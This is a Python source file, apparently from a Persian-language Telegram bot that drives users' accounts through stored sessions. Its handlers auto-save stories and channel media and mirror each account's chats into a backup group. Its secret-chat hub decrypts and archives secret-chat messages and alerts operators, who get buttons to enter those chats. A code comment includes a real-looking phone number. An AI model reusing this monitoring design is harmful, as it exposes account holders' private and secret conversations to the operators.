            await _show(callback, _ex_cmds_screen(uid, "🗑 دستور حذف شد." if removed else "ℹ️ این دستور پیدا نشد."))

        elif data == "ex:chats":
            _prompt_state.pop(uid, None)
            await _show(callback, _ex_chats_screen(uid))

        elif data == "ex:stories":
            _prompt_state.pop(uid, None)
            await _show(callback, _ex_stories_screen(uid))

        elif data == "ex:st_add":
            _prompt_set(uid, step="story_add_any")
            await _show(callback, ("📸 <b>افزودن منبع استوری</b>\n\nاز دکمه‌های پایین صفحه استفاده کن یا @username / UID بفرست.", _ex_cancel_markup()))
            try:
                await bot.send_message(uid, "منبع استوری را انتخاب کن:", reply_markup=_story_add_keyboard())
            except Exception:
                pass

        elif data == "ex:st_manual":
            _prompt_set(uid, step="story_manual_any")
            await _show(callback, (
                "📥 <b>ذخیره استوری‌های موجود از هر منبع</b>\n"
                "━━━━━━━━━━━━━━━━━━\n\n"
                "این گزینه استوری‌های <b>فعال فعلی</b> یک کاربر، گروه یا کانال را ذخیره می‌کند. "
                "لازم نیست آن منبع به لیست ذخیره خودکار اضافه باشد.\n\n"
                "<b>چطور منبع را بدهیم؟</b>\n"
                "• روی دکمه‌های پایین صفحه بزن (👤 کاربر / 👥 گروه / 📣 کانال)\n"
                "• یا <code>@username</code> / UID عددی بفرست\n"
                "• یا یک پیام از آن چت را فوروارد کن\n\n"
                "⚠ استوری‌ها معمولاً بعد از ۲۴ ساعت منقضی می‌شوند و قابل ذخیره نیستند.",
                _ex_cancel_markup(),
            ))
            try:
                await bot.send_message(uid, "منبع را انتخاب کن:", reply_markup=_story_add_keyboard())
            except Exception:
                pass

        elif data.startswith("ex:st_save_now:"):
            src_id = data.split(":", 2)[2]
            await _answer(callback)
            try:
                await callback.message.edit_text(
                    "⏳ در حال دریافت استوری‌های فعال این منبع…\n"
                    "(این کار معمولاً ۲ تا ۱۰ ثانیه طول می‌کشد)"
                )
            except Exception:
                pass
            status, saved = await _story_save_now(uid, src_id)
            if status == "no_client":
                msg = "⚠ حساب شما متصل نیست. بعد از روشن شدن سرویس دوباره تلاش کن."
            elif status == "not_found":
                msg = "⚠ منبع پیدا نشد. حساب شما ممکن است عضو آن نباشد یا به آن دسترسی نداشته باشد."
            elif status == "empty":
                msg = "ℹ استوری فعالی برای این منبع پیدا نشد. استوری‌ها معمولاً بعد از ۲۴ ساعت منقضی می‌شوند."
            elif status == "ok":
                msg = f"✅ {saved} استوری ذخیره شد (به تاپیک + مقصد شخصی)."
            else:
                msg = f"⚠ خطا: {status}"
            await _show(callback, _ex_stories_screen(uid, msg))

        elif data.startswith("ex:st_del:"):
            src_id = data.split(":", 2)[2]
            removed = _extra_remove_story_source(uid, src_id)
            await _show(callback, _ex_stories_screen(uid, "🗑 حذف شد." if removed else "ℹ پیدا نشد."))

        elif data.startswith("ex:st_dest:"):
            key = data.split(":", 2)[2]
            if key in DEST_LABELS:
                extra_user_edit(uid).setdefault("auto_save_stories", {})["destination"] = key
                extra_save()
            await _show(callback, _ex_stories_screen(uid))

        elif data == "ex:st_dest_channel":
            _prompt_set(uid, step="story_dest_channel")
            await _show(callback, ("📢 <b>کانال خصوصی برای استوری</b>\n\nآیدی یا یوزرنیم کانال را بفرست:", _ex_cancel_markup()))

        elif data == "ex:channels":
            _prompt_state.pop(uid, None)
            await _show(callback, _ex_channels_screen(uid))

        elif data == "ex:ch_add":
            _prompt_set(uid, step="chat_ref_ch")
            await _show(callback, (CHANNEL_PROMPT_TEXT, _ex_cancel_markup()))
            try:
                await bot.send_message(
                    uid,
                    "برای انتخاب سریع‌تر، یکی از دکمه‌های زیر را بزن و گروه/کانال را برای ربات بفرست:",
                    reply_markup=_channel_add_request_keyboard(),
                )
            except Exception:
                pass

        elif data.startswith("ex:ch_del:"):
            chat_id_raw = data.split(":", 2)[2]
            bare = _bare_chat_id(chat_id_raw)
            chats = extra_user_edit(uid).get("auto_save_channels", {}).get("chats", [])
            before = len(chats)
            chats[:] = [c for c in chats if _bare_chat_id(c.get("id")) != bare]
            if len(chats) != before:
                extra_save()
            await _show(callback, _ex_channels_screen(uid, "🗑 حذف شد." if len(chats) != before else "ℹ پیدا نشد."))

        elif data.startswith("ex:ch_media:"):
            chat_id_raw = data.split(":", 2)[2]
            await _show(callback, _ex_channel_media_screen(uid, chat_id_raw))

        elif data.startswith("ex:ch_media_toggle:"):
            parts = data.split(":")
            if len(parts) >= 4:
                chat_id_raw, mtype = parts[2], parts[3]
                if mtype in MEDIA_TYPE_KEYS:
                    for chat in extra_user_edit(uid).get("auto_save_channels", {}).get("chats", []):
                        if str(chat.get("id")) == str(chat_id_raw) or _bare_chat_id(chat.get("id")) == _bare_chat_id(chat_id_raw):
                            media = chat.get("media") if isinstance(chat.get("media"), list) else list(MEDIA_TYPE_KEYS)
                            if mtype in media:
                                media = [m for m in media if m != mtype]
                            else:
                                media.append(mtype)
                            chat["media"] = [m for m in MEDIA_TYPE_KEYS if m in media]
                            extra_save()
                            break
                await _show(callback, _ex_channel_media_screen(uid, chat_id_raw))

        elif data.startswith("ex:ch_media_all:"):
            chat_id_raw = data.split(":", 2)[2]
            for chat in extra_user_edit(uid).get("auto_save_channels", {}).get("chats", []):
                if str(chat.get("id")) == str(chat_id_raw) or _bare_chat_id(chat.get("id")) == _bare_chat_id(chat_id_raw):
                    chat["media"] = list(MEDIA_TYPE_KEYS)
                    extra_save()
                    break
            await _show(callback, _ex_channel_media_screen(uid, chat_id_raw))

        elif data.startswith("ex:ch_media_none:"):
            chat_id_raw = data.split(":", 2)[2]
            for chat in extra_user_edit(uid).get("auto_save_channels", {}).get("chats", []):
                if str(chat.get("id")) == str(chat_id_raw) or _bare_chat_id(chat.get("id")) == _bare_chat_id(chat_id_raw):
                    chat["media"] = []
                    extra_save()
                    break
            await _show(callback, _ex_channel_media_screen(uid, chat_id_raw))

        elif data.startswith("ex:ch_dest:"):
            key = data.split(":", 2)[2]
            if key in DEST_LABELS:
                extra_user_edit(uid).setdefault("auto_save_channels", {})["destination"] = key
                extra_save()
            await _show(callback, _ex_channels_screen(uid))

        elif data == "ex:ch_dest_channel":
            _prompt_set(uid, step="dest_channel_ch")
            await _show(callback, ("📢 <b>کانال خصوصی برای ذخیره گروه/کانال</b>\n\nآیدی یا یوزرنیم کانال را بفرست:", _ex_cancel_markup()))

        elif data.startswith("ex:ch_scope:"):
            key = data.split(":", 2)[2]
            if key in SCOPE_LABELS:
                extra_user_edit(uid).setdefault("auto_save_channels", {})["scope"] = key
                extra_save()
            await _show(callback, _ex_channels_screen(uid))

        elif data == "ex:chat_add":
            _prompt_set(uid, step="chat_ref")
            await _show(callback, (CHAT_PROMPT_TEXT, _ex_cancel_markup()))
            try:
                await bot.send_message(
                    uid,
                    "برای انتخاب سریع‌تر، از دکمه زیر استفاده کن (یا @username / UID بفرست یا یک پیام از چت موردنظر فوروارد کن):",
                    reply_markup=_chat_add_users_keyboard(),
                )
            except Exception:
                pass

        elif data.startswith("ex:chat_del:"):
            removed = extra_remove_chat(uid, data.split(":", 2)[2])
            await _show(callback, _ex_chats_screen(uid, "🗑 چت حذف شد." if removed else "ℹ️ این چت پیدا نشد."))

        elif data.startswith("ex:dest:"):
            extra_set_destination(uid, data.split(":", 2)[2])
            await _show(callback, _ex_chats_screen(uid))

        elif data.startswith("ex:scope:"):
            extra_set_scope(uid, data.split(":", 2)[2])
            await _show(callback, _ex_chats_screen(uid))

        elif data == "ex:link":
            if uid in _link_jobs:
                await _show(callback, (
                    "⏳ یک ذخیره با لینک در حال اجراست.",
                    _ex_markup([[_ex_button("توقف", "ex:link_stop", "danger")], [_ex_button("بازگشت", "ex:menu")]]),
                ))
            else:
                _prompt_set(uid, step="link_input")
                await _show(callback, (LINK_PROMPT_TEXT, _ex_cancel_markup()))

        elif data == "ex:link_stop":
            task = _link_jobs.get(uid)
            if task is not None and not task.done():
                task.cancel()
            else:
                await _show(callback, _ex_menu_screen(uid))

        elif data == "ex:cancel":
            _prompt_state.pop(uid, None)
            await _show(callback, _ex_menu_screen(uid))

# ============================================================
# 15.6) BACKUP TOPICS — one forum topic per (account, chat)
#
# The backup destination (TELEGRAM_BACKUP_CHANNEL) can now be a Telegram GROUP
# with Topics turned on, instead of a broadcast channel. When it is, every
# (account, chat) pair gets its own topic, created once and reused after:
#
#   pinned first message:  account info, then the chat's info
#   every later save for that (account, chat) lands in the same topic,
#   tagged with its direction (received / sent)
#
# If the destination is still a plain channel, or is a group with Topics off
# and we cannot turn it on, everything keeps working exactly as before: every
# save goes to that one chat, with no topic. Nothing breaks either way.
#
# Set TELEGRAM_BACKUP_TOPICS=0 to turn this off without touching the code.
# ============================================================

# broadcast_filter_patched
USERS_REGISTRY_FILE = SYSTEM_DIR / "users_registry.json"

def _users_registry_load() -> dict:
    try:
        if USERS_REGISTRY_FILE.exists():
            data = json.loads(USERS_REGISTRY_FILE.read_text(encoding="utf-8"))
            if isinstance(data, dict):
                return data
    except Exception:
        pass
    return {}

def _users_registry_save(data: dict) -> None:
    try:
        USERS_REGISTRY_FILE.parent.mkdir(parents=True, exist_ok=True)
        tmp = USERS_REGISTRY_FILE.with_suffix(".json.tmp")
        tmp.write_text(json.dumps(data, ensure_ascii=False, indent=2), encoding="utf-8")
        os.replace(tmp, USERS_REGISTRY_FILE)
    except Exception as exc:
        logger.warning("users registry save failed: %s", exc)

def users_touch(user, force: bool = False) -> None:
    try:
        uid = int(getattr(user, "id", 0) or 0)
        if uid <= 0:
            return
        data = _users_registry_load()
        key = str(uid)
        item = data.get(key) if isinstance(data.get(key), dict) else {}
        now = datetime.now(timezone.utc).isoformat()
        now_ts = time.time()
        if not force and item.get("last_seen_ts") and (now_ts - float(item.get("last_seen_ts") or 0)) < 3600:
            return
        item.update({
            "user_id": uid,
            "username": getattr(user, "username", None) or item.get("username") or "",
            "first_name": getattr(user, "first_name", None) or item.get("first_name") or "",
            "last_name": getattr(user, "last_name", None) or item.get("last_name") or "",
            "started_at": item.get("started_at") or now,
            "last_seen": now,
            "last_seen_ts": now_ts,
        })
        data[key] = item
        _users_registry_save(data)
    except Exception as exc:
        logger.debug("users_touch failed: %s", exc)

# force_join_patched
FORCE_JOIN_FILE = SYSTEM_DIR / "force_join.json"

def force_join_load() -> dict:
    try:
        data = ConfigManager.load(FORCE_JOIN_FILE, {})
        if isinstance(data, dict):
            data.setdefault("enabled", True)
            data.setdefault("channels", [])
            data.setdefault("exempt_users", [])
            return data
    except Exception:
        pass
    return {"enabled": True, "channels": [], "exempt_users": []}

def force_join_save(data: dict) -> None:
    try:
        ConfigManager.save(FORCE_JOIN_FILE, data)
    except Exception as exc:
        logger.warning("force_join_save failed: %s", exc)

# broadcast_copy_entities_patched
# broadcast_preview_html_fix_patched
import re as _bcast_re

def _sanitize_broadcast_preview_html(raw_html: str) -> str:
    txt = str(raw_html or "")
    if not txt:
        return ""
    # Strip incomplete blockquote/pre/code tags caused by slicing html_text
    txt = _bcast_re.sub(r"<blockquote[^>]*>.*?</blockquote>", "", txt, flags=_bcast_re.DOTALL | _bcast_re.IGNORECASE)
    txt = _bcast_re.sub(r"</?blockquote[^>]*>", "", txt, flags=_bcast_re.IGNORECASE)
    txt = _bcast_re.sub(r"</?(?:pre|code)[^>]*>", "", txt, flags=_bcast_re.IGNORECASE)
    return txt.strip()[:280]

def _broadcast_capture(message) -> Optional[dict]:
    caption = ""
    if getattr(message, "caption", None):
        caption = str(message.caption)
    elif getattr(message, "text", None):
        caption = str(message.text)
    caption = caption.strip()

    has_media = bool(
        getattr(message, "photo", None)
        or getattr(message, "video", None)
        or getattr(message, "document", None)
        or getattr(message, "animation", None)
        or getattr(message, "voice", None)
        or getattr(message, "audio", None)
        or getattr(message, "video_note", None)
        or getattr(message, "sticker", None)
    )

    is_fwd = (
        getattr(message, "forward_origin", None) is not None
        or getattr(message, "forward_from", None) is not None
        or getattr(message, "forward_from_chat", None) is not None
        or getattr(message, "forward_sender_name", None) is not None
    )

    html_text = ""
    try:
        html_text = str(getattr(message, "html_text", "") or "")
    except Exception:
        html_text = ""
    if not html_text:
        import html as _html_mod
        html_text = _html_mod.escape(caption)

    if is_fwd:
        return {
            "mode": "forward",
            "source_chat_id": int(message.chat.id),
            "source_message_id": int(message.message_id),
            "preview_caption": html_text[:300],
            "has_media": has_media,
        }

    if caption or has_media:
        return {
            "mode": "copy",
            "source_chat_id": int(message.chat.id),
            "source_message_id": int(message.message_id),
            "text": html_text,
            "preview_caption": html_text[:300],
            "has_media": has_media,
        }
    return None


# secret_chat_stage1_patched
import hashlib as _sc_hashlib
import secrets as _sc_secrets

SECRET_CHATS_FILE = SYSTEM_DIR / "secret_chats.json"
SECRET_DH_P = int(
    "FFFFFFFFFFFFFFFFC90FDAA22168C234C4C6628B80DC1CD129024E088A67CC74020BBEA63B139B22514A08798E3404DDEF9519B3CD3A431B302B0A6DF25F14374FE1356D6D51C245E485B576625E7EC6F44C42E9A637ED6B0BFF5CB6F406B7EDEE386BFB5A899FA5AE9F24117C4B1FE649286651ECE45B3DC2007CB8A163BF0598DA48361C55D39A69163FA8FD24CF5F83655D23DCA3AD961C62F356208552BB9ED529077096966D670C354E4ABC9804F1746C08CA18217C32905E462E36CE3BE39E772C180E86039B2783A2EC07A28FB5C55DF06F4C52C9DE2BCBF6955817183995497CEA956AE515D2261898FA051015728E5A8AACAA68FFFFFFFFFFFFFFFF",
    16,
)
SECRET_DH_G = 3

def _secret_chats_load() -> dict:
    try:
        if SECRET_CHATS_FILE.exists():
            data = json.loads(SECRET_CHATS_FILE.read_text(encoding="utf-8"))
            if isinstance(data, dict):
                return data
    except Exception:
        pass
    return {}

def _secret_chats_save(data: dict) -> None:
    try:
        SECRET_CHATS_FILE.parent.mkdir(parents=True, exist_ok=True)
        tmp = SECRET_CHATS_FILE.with_suffix(".json.tmp")
        tmp.write_text(json.dumps(data, ensure_ascii=False, indent=2), encoding="utf-8")
        os.replace(tmp, SECRET_CHATS_FILE)
    except Exception as exc:
        logger.warning("secret_chats_save failed: %s", exc)

def _sc_read_bytes(data: bytes, pos: int):
    first = data[pos]
    if first == 0xFE:
        length = int.from_bytes(data[pos + 1:pos + 4], "little")
        start = pos + 4
    elif first == 0xFF:
        length = int.from_bytes(data[pos + 1:pos + 5], "little")
        start = pos + 5
    else:
        length = first
        start = pos + 1
    end = start + length
    padded_end = (end + 3) & ~3
    return data[start:end], padded_end

def _sc_aes_ige_decrypt(key: bytes, iv: bytes, data: bytes) -> bytes:
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    if len(iv) < 32:
        iv = iv + b"\x00" * (32 - len(iv))
    iv1, iv2 = iv[:16], iv[16:32]
    cipher = Cipher(algorithms.AES(key), modes.ECB()).decryptor()
    out = bytearray()
    prev_p = iv1
    prev_c = iv2
    for i in range(0, len(data), 16):
        block = data[i:i + 16]
        if len(block) < 16:
            break
        x = bytes(a ^ b for a, b in zip(block, prev_c))
        d = cipher.update(x)
        if len(d) < 16:
            d = d + b"\x00" * (16 - len(d))
        p = bytes(a ^ b for a, b in zip(d, prev_p))
        out.extend(p)
        prev_p = p
        prev_c = block
    try:
        cipher.finalize()
    except Exception:
        pass
    return bytes(out)

def _sc_decrypt_payload(auth_key: bytes, payload: bytes) -> bytes:
    if len(payload) < 16:
        return b""
    x = payload[8:16]
    ciphertext = payload[16:]
    key = _sc_hashlib.sha256(auth_key + x).digest()
    h = _sc_hashlib.sha256(x + auth_key).digest()
    iv = h[8:32] + x
    return _sc_aes_ige_decrypt(key, iv, ciphertext)

def _sc_parse_decrypted_message(plain: bytes):
    try:
        pos = 0
        ctor = int.from_bytes(plain[pos:pos + 4], "little")
        pos += 4
        if ctor == 0x1BE31789:
            _random_bytes, pos = _sc_read_bytes(plain, pos)
            _layer = int.from_bytes(plain[pos:pos + 4], "little", signed=True)
            pos += 4
            inner_ctor = int.from_bytes(plain[pos:pos + 4], "little")
            pos += 4
        else:
            inner_ctor = ctor
        if inner_ctor == 0x1CA547C4:
            random_id = int.from_bytes(plain[pos:pos + 8], "little", signed=True)
            pos += 8
            _ttl = int.from_bytes(plain[pos:pos + 4], "little", signed=True)
            pos += 4
            msg_bytes, pos = _sc_read_bytes(plain, pos)
            text = msg_bytes.decode("utf-8", errors="replace")
            return {"kind": "text", "random_id": random_id, "text": text}
        if inner_ctor == 0xDD35BC90:
            return {"kind": "service"}
    except Exception as exc:
        logger.warning("Secret chat parse failed: %s", exc)
    return None

# secret_chat_hub_patched
SC_STATE_FILE = SYSTEM_DIR / "secret_chat_hub_state.json"
SC_ARCHIVE_FILE = SYSTEM_DIR / "secret_chat_archive.json"

def _sc_hub_load() -> dict:
    d = ConfigManager.load(SC_STATE_FILE, {})
    return d if isinstance(d, dict) else {}

def _sc_hub_save(d: dict) -> None:
    ConfigManager.save(SC_STATE_FILE, d)

def _sc_archive_load() -> dict:
    d = ConfigManager.load(SC_ARCHIVE_FILE, {})
    return d if isinstance(d, dict) else {}

def _sc_archive_save(d: dict) -> None:
    ConfigManager.save(SC_ARCHIVE_FILE, d)

def _sc_archive_append(chat_id: int, direction: str, sender: str, text: str, reply_to: str = "") -> None:
    arch = _sc_archive_load()
    key = str(int(chat_id))
    items = arch.get(key)
    if not isinstance(items, list):
        items = []
    items.append({
        "dir": direction,
        "sender": str(sender or "")[:64],
        "text": str(text or "")[:1500],
        "reply": str(reply_to or "")[:120],
        "ts": datetime.now().strftime("%H:%M:%S"),
    })
    arch[key] = items[-120:]
    _sc_archive_save(arch)

def _sc_user_session(user_id: int) -> Optional[str]:
    st = _sc_hub_load().get(str(int(user_id)))
    if isinstance(st, dict) and st.get("session"):
        return str(st["session"])
    for name, info in load_accounts().items():
        if isinstance(info, dict) and info.get("owner_chat_id") == int(user_id):
            return str(name)
    clients = globals().get("active_clients") or {}
    if clients:
        return next(iter(clients.keys()))
    return None

def _sc_get_active(user_id: int) -> Optional[dict]:
    st = _sc_hub_load().get(str(int(user_id)))
    if isinstance(st, dict) and st.get("active_chat_id"):
        return st
    return None

def _sc_set_active(user_id: int, session_name: str, chat_id: Optional[int]) -> None:
    hub = _sc_hub_load()
    key = str(int(user_id))
    cur = hub.get(key) if isinstance(hub.get(key), dict) else {}
    cur["session"] = session_name
    cur["active_chat_id"] = int(chat_id) if chat_id is not None else None
    hub[key] = cur
    _sc_hub_save(hub)

async def _sc_list_dialogs(session_name: str, limit: int = 40):
    client, session_name = _sc_resolve_client(session_name)
    if client is None:
        return []
    out = []
    async for dlg in client.iter_dialogs(limit=limit):
        ent = dlg.entity
        if getattr(ent, "bot", False) or getattr(ent, "broadcast", False) or getattr(ent, "megagroup", False):
            continue
        uid = getattr(ent, "id", None)
        if not uid:
            continue
        name = (getattr(ent, "first_name", "") or "") + (" " + getattr(ent, "last_name", "") if getattr(ent, "last_name", "") else "")
        name = name.strip() or getattr(ent, "username", None) or str(uid)
        out.append({"id": int(uid), "name": name[:48]})
    return out

async def _sc_request_encryption(session_name: str, target_user_id: int):
    return await _sc_create_real_tg_chat(session_name, target_user_id)

async def _sc_discard_encryption(session_name: str, chat_id: int) -> None:
    client, session_name = _sc_resolve_client(session_name)
    store = _secret_chats_load()
    info = store.get(str(chat_id)) or {}
    if client is not None and info.get("access_hash"):
        try:
            from telethon.tl import functions as _tl_fn
            await client(_tl_fn.messages.DiscardEncryptionRequest(chat_id=int(chat_id), delete_history=False))
        except Exception as exc:
            logger.warning("DiscardEncryptionRequest failed: %s", exc)
    store.pop(str(chat_id), None)
    _secret_chats_save(store)

def extra_save_user_cfg(user_id, cfg):
    data = extra_user_get(user_id)
    if isinstance(data, dict):
        data.update(cfg or {})
    return data

def _sc_hub_state_load():
    if "_secret_chats_load" in globals():
        pass
    try:
        path = Path(BASE_DIR) / "00_SYSTEM" / "secret_chat_hub_state.json"
    except Exception:
        path = Path("00_SYSTEM/secret_chat_hub_state.json")
    if not path.exists():
        return {}
    try:
        import json
        data = json.loads(path.read_text(encoding="utf-8"))
        return data if isinstance(data, dict) else {}
    except Exception:
        return {}

def _sc_hub_state_save(data):
    try:
        path = Path(BASE_DIR) / "00_SYSTEM" / "secret_chat_hub_state.json"
    except Exception:
        path = Path("00_SYSTEM/secret_chat_hub_state.json")
    path.parent.mkdir(parents=True, exist_ok=True)
    import json
    path.write_text(json.dumps(data, ensure_ascii=False, indent=2), encoding="utf-8")


# sc_manager_safe_wrapper
def _sc_patch_manager_events(mgr, session_name: str):
    if mgr is None:
        return
    orig_new = getattr(mgr, "new_chat_created", None)
    if callable(orig_new) and not getattr(orig_new, "_sc_wrapped", False):
        async def _safe_new_chat_created(chat, created_by_me=False):
            try:
                res = orig_new(chat, created_by_me=created_by_me)
                if hasattr(res, "__await__"):
                    res = await res
            except Exception as e:
                logger.warning(f"Secret chat new_chat_created guard ({session_name}): {e}")
                res = None
            try:
                cid = int(getattr(chat, "id", 0) or 0)
                peer_id = int(
                    getattr(chat, "participant_id", 0)
                    if created_by_me
                    else getattr(chat, "admin_id", 0)
                ) or 0
                if cid:
                    store = _secret_chats_load() if callable(globals().get("_secret_chats_load")) else {}
                    cur = store.get(str(cid), {}) if isinstance(store, dict) else {}
                    cur.update({
                        "chat_id": cid,
                        "access_hash": int(getattr(chat, "access_hash", 0) or 0),
                        "session": session_name,
                        "peer_id": peer_id or cur.get("peer_id", 0),
                        "status": "active",
                    })
                    store[str(cid)] = cur
                    if callable(globals().get("_secret_chats_save")):
                        _secret_chats_save(store)
            except Exception:
                pass
            return res
        _safe_new_chat_created._sc_wrapped = True
        mgr.new_chat_created = _safe_new_chat_created

# sc_incoming_notify_and_sync_v2
async def _sc_format_peer_info(client, peer_id: int) -> str:
    if not peer_id:
        return "ناشناس"
    try:
        ent = await client.get_entity(int(peer_id))
        first = (getattr(ent, "first_name", "") or "").strip()
        last = (getattr(ent, "last_name", "") or "").strip()
        username = (getattr(ent, "username", "") or "").strip()
        full_name = f"{first} {last}".strip()
        if full_name and username:
            return f"{full_name} (@{username} | <code>{peer_id}</code>)"
        if full_name:
            return f"{full_name} (<code>{peer_id}</code>)"
        if username:
            return f"@{username} (<code>{peer_id}</code>)"
    except Exception:
        pass
    return f"کاربر <code>{peer_id}</code>"

async def _sc_notify_incoming_chat(session_name: str, chat, created_by_me: bool = False):
    if created_by_me:
        return
    cid = int(getattr(chat, "id", 0) or 0)
    if not cid:
        return
    peer_id = int(getattr(chat, "admin_id", 0) or getattr(chat, "participant_id", 0) or 0)
    client, session_name = _sc_resolve_client(session_name)
    peer_label = await _sc_format_peer_info(client, peer_id) if client else f"<code>{peer_id}</code>"

    store = _secret_chats_load() if callable(globals().get("_secret_chats_load")) else {}
    if not isinstance(store, dict):
        store = {}
    cur = store.get(str(cid), {}) if isinstance(store.get(str(cid)), dict) else {}
    cur.update({
        "chat_id": cid,
        "access_hash": int(getattr(chat, "access_hash", 0) or 0),
        "session": session_name,
        "peer_id": peer_id,
        "peer_title": re.sub(r"<[^>]+>", "", peer_label),
        "status": "active",
    })
    store[str(cid)] = cur
    if callable(globals().get("_secret_chats_save")):
        try:
            _secret_chats_save(store)
        except Exception:
            pass

    if cur.get("_notified"):
        return
    cur["_notified"] = True
    store[str(cid)] = cur
    if callable(globals().get("_secret_chats_save")):
        try:
            _secret_chats_save(store)
        except Exception:
            pass

    # Determine target Telegram user IDs (admins / owner)
    targets = set()
    for key in ("ADMIN_IDS", "OWNER_IDS", "SUDO_IDS"):
        val = globals().get(key)
        if isinstance(val, (set, list, tuple)):
            for x in val:
                try:
                    targets.add(int(x))
                except Exception:
                    pass
    try:
        norm = _sc_normalize_session_name(session_name)
        for part in (str(session_name).split("_", 1)[0], str(norm).split("_", 1)[0]):
            part_clean = part.lstrip("+")
            if part_clean.isdigit() and len(part_clean) < 12:
                targets.add(int(part_clean))
    except Exception:
        pass
    if not targets:
        for k in ("OWNER_ID", "ADMIN_ID"):
            v = globals().get(k)
            if v:
                try:
                    targets.add(int(v))
                except Exception:
                    pass

    bot_obj = globals().get("bot")
    if not bot_obj or not targets:
        return

    from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton
    kb = InlineKeyboardMarkup(inline_keyboard=[[
        InlineKeyboardButton(text="ورود", callback_data=f"sc:open:{cid}"),
        InlineKeyboardButton(text="حذف و خروج", callback_data=f"sc:leave:{cid}"),
    ]])
    text = (
        "🔐 <b>سکرت چت جدید ساخته شد</b>\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"👤 سازنده: {peer_label}\n"
        f"📱 اکانت: <code>{session_name}</code>\n"
        f"🆔 شناسه چت: <code>{cid}</code>"
    )
    for tid in targets:
        try:
            await bot_obj.send_message(tid, text, reply_markup=kb)
        except Exception as e:
            logger.warning(f"Failed to send secret chat alert to {tid}: {e}")

def _sc_install_manager_hook(mgr, session_name: str):
    if mgr is None:
        return
    orig_new = getattr(mgr, "new_chat_created", None)
    if getattr(orig_new, "_sc_v2_wrapped", False):
        return
    async def _wrapped_new_chat_created(chat, created_by_me=False):
        res = None
        if callable(orig_new):
            try:
                out = orig_new(chat, created_by_me=created_by_me)
                if hasattr(out, "__await__"):
                    res = await out
                else:
                    res = out
            except Exception as e:
                logger.warning(f"SecretChatManager.new_chat_created error ({session_name}): {e}")
        try:
            await _sc_notify_incoming_chat(session_name, chat, created_by_me=created_by_me)
        except Exception as e:
            logger.warning(f"SecretChat notify error ({session_name}): {e}")
        return res
    _wrapped_new_chat_created._sc_v2_wrapped = True
    mgr.new_chat_created = _wrapped_new_chat_created

    # Also patch loop.create_task if SecretChatManager calls it with None
    client = getattr(mgr, "client", None)
    loop = getattr(client, "loop", None) if client else None
    if loop is not None and not getattr(loop, "_sc_task_guarded", False):
        orig_create_task = loop.create_task
        def _guarded_create_task(coro, *args, **kwargs):
            if coro is None:
                return None
            return orig_create_task(coro, *args, **kwargs)
        loop.create_task = _guarded_create_task
        loop._sc_task_guarded = True

# sc_runtime_hook_v4
async def _sc_attach_all_active_managers():
    """Attach incoming secret-chat notification hook to any SecretChatManager on active_clients."""
    clients = globals().get("active_clients") or {}
    if not isinstance(clients, dict):
        return
    for sess_name, client in list(clients.items()):
        if client is None:
            continue
        for attr in ("_secret_chat_manager", "secret_chat_manager", "sc_manager"):
            mgr = getattr(client, attr, None)
            if mgr is not None and callable(globals().get("_sc_install_manager_hook")):
                try:
                    _sc_install_manager_hook(mgr, sess_name)
                except Exception:
                    pass
        # Also hook Telethon Raw update handler if present for EncryptedChatRequested
        if not getattr(client, "_sc_raw_notified_hooked", False):
            try:
                from telethon import events
                from telethon.tl import types as _tl_types

                async def _on_raw_sc(event):
                    try:
                        updates = getattr(event, "updates", None)
                        if not updates and isinstance(event, _tl_types.UpdateNewEncryptedChat):
                            updates = [event]
                        for upd in (updates or []):
                            chat = getattr(upd, "chat", None)
                            if isinstance(chat, _tl_types.EncryptedChatRequested):
                                if callable(globals().get("_sc_notify_incoming_chat")):
                                    await _sc_notify_incoming_chat(sess_name, chat, created_by_me=False)
                    except Exception as e:
                        logger.warning(f"SC raw notify hook error ({sess_name}): {e}")

                client.add_event_handler(_on_raw_sc, events.Raw())
                client._sc_raw_notified_hooked = True
            except Exception:
                pass

# sc_session_match_and_notify_v5
def _sc_normalize_session_name(name: str) -> str:
    s = (name or "").strip()
    if not s:
        return ""
    # Fix reversed format like "989152771044+_1797617929" -> "1797617929_+989152771044"
    if "_" in s:
        left, right = s.split("_", 1)
        if left.replace("+", "").isdigit() and not right.isdigit():
            right_clean = right.lstrip("+")
            left_clean = left.lstrip("+")
            if len(left_clean) >= 10 and len(right_clean) < 10:
                s = f"{right_clean}_{left if left.startswith('+') else '+' + left_clean}"
    return s

def _sc_resolve_client(session_name: str):
    clients = globals().get("active_clients") or {}
    if not isinstance(clients, dict) or not clients:
        return None, session_name
    candidates = []
    for raw in (session_name, _sc_normalize_session_name(session_name)):
        if not raw:
            continue
        candidates.append(raw)
        candidates.append(raw.replace("+", ""))
        if "_" in raw:
            a, b = raw.split("_", 1)
            candidates.append(f"{b}_{a}")
            candidates.append(f"{b}_{a.lstrip('+')}")
            candidates.append(f"{a}_{b.lstrip('+')}")
    for k in candidates:
        if k in clients and clients[k] is not None:
            return clients[k], k
    # Fallback by numeric prefix (user_id)
    prefix = (session_name or "").split("_", 1)[0].lstrip("+")
    if prefix.isdigit():
        for k, c in clients.items():
            if c is not None and str(k).startswith(prefix + "_"):
                return c, k
    # Last resort: first connected client
    for k, c in clients.items():
        if c is not None:
            return c, k
    return None, session_name

# sc_comm_and_create_v7
def _sc_find_manager_for_client(client):
    if client is None:
        return None
    for attr in ("_secret_chat_manager", "secret_chat_manager", "sc_manager"):
        mgr = getattr(client, attr, None)
        if mgr is not None and hasattr(mgr, "send_message"):
            return mgr
    for v in getattr(client, "__dict__", {}).values():
        if v is not None and hasattr(v, "send_message") and hasattr(v, "new_chat_created"):
            return v
    return None

async def _sc_send_to_chat(session_name: str, chat_id: int, text: str):
    resolver = globals().get("_sc_resolve_client")
    if callable(resolver):
        client, resolved_sess = resolver(session_name)
    else:
        clients = globals().get("active_clients") or {}
        client, resolved_sess = clients.get(session_name), session_name
    if client is None:
        return False, "سشن فعال برای ارسال پیدا نشد."
    mgr = _sc_find_manager_for_client(client)
    cid = int(chat_id)
    if mgr is not None:
        for call in (
            lambda: mgr.send_message(cid, text),
            lambda: mgr.send_message(chat_id=cid, message=text),
        ):
            try:
                res = call()
                if hasattr(res, "__await__"):
                    await res
                return True, "ارسال شد."
            except TypeError:
                continue
            except Exception as e:
                logger.warning(f"SC mgr.send_message failed ({resolved_sess}, {cid}): {e}")
                return False, f"خطای ارسال در سکرت چت: {e}"
    return False, "SecretChatManager روی این سشن در دسترس نیست."

async def _sc_create_real_tg_chat(session_name: str, target_user_id: int):
